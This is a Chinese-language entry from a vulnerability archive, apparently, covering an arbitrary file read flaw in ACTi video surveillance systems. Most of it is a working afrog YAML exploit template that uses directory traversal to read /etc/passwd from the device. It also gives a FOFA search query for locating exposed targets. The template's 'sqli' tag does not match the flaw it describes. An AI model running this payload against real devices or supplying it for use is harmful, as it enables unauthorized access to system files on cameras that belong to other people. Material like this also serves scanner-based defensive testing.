---
title: 'acti-video-read-file: ACTI 视频监控 images 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ACTI视频监控images
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/acti-video-read-file.yaml
biupoc_url: https://poc.biu.life/ti/5SZ9supmmUZ36hXhFl0NWRk7naNzwkpkn2ev89XI4hjbJ7x3nvDXcgkiaf6sL_PZDv-ngOSVflJIZEIEFgLOWxsVGutO_YBTi2apG4qvnQw-dokoooOgrvSfkh3KiaR5z9c
references:
- https://peiqi.wgpsec.org/wiki/iot/ACTI/ACTI%20%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%20images%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.cnblogs.com/hmesed/p/16292252.html
- https://www.ddpoc.com/DVB-2021-2690.html
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/ACTI-Camera-images-File-read.json
- https://github.com/Threekiii/Awesome-POC
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/ACTI/ACTI%20%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# acti-video-read-file: ACTI 视频监控 images 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5SZ9supmmUZ36hXhFl0NWRk7naNzwkpkn2ev89XI4hjbJ7x3nvDXcgkiaf6sL_PZDv-ngOSVflJIZEIEFgLOWxsVGutO_YBTi2apG4qvnQw-dokoooOgrvSfkh3KiaR5z9c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ACTI视频监控images
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ACTI 视频监控 存在任意文件读取漏洞fofa: app="ACTi-视频监控"

## PoC

```yaml
id: acti-video-read-file

info:
  name: ACTI 视频监控 images 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    ACTI 视频监控 存在任意文件读取漏洞
    fofa: app="ACTi-视频监控"
  tags: acti,sqli
  created: 2025/03/21

rules:
  r0:
    request:
      method: GET
      path: /images/../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_acti-video-read-file-acti-视频监控-images-任意文件读取漏洞.yaml`](../../pocs/2025/2025_acti-video-read-file-acti-视频监控-images-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/acti-video-read-file.yaml
- https://peiqi.wgpsec.org/wiki/iot/ACTI/ACTI%20%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%20images%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.cnblogs.com/hmesed/p/16292252.html
- https://www.ddpoc.com/DVB-2021-2690.html
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/ACTI-Camera-images-File-read.json
- https://github.com/Threekiii/Awesome-POC
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/ACTI/ACTI%20%E8%A7%86%E9%A2%91%E7%9B%91%E6%8E%A7%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
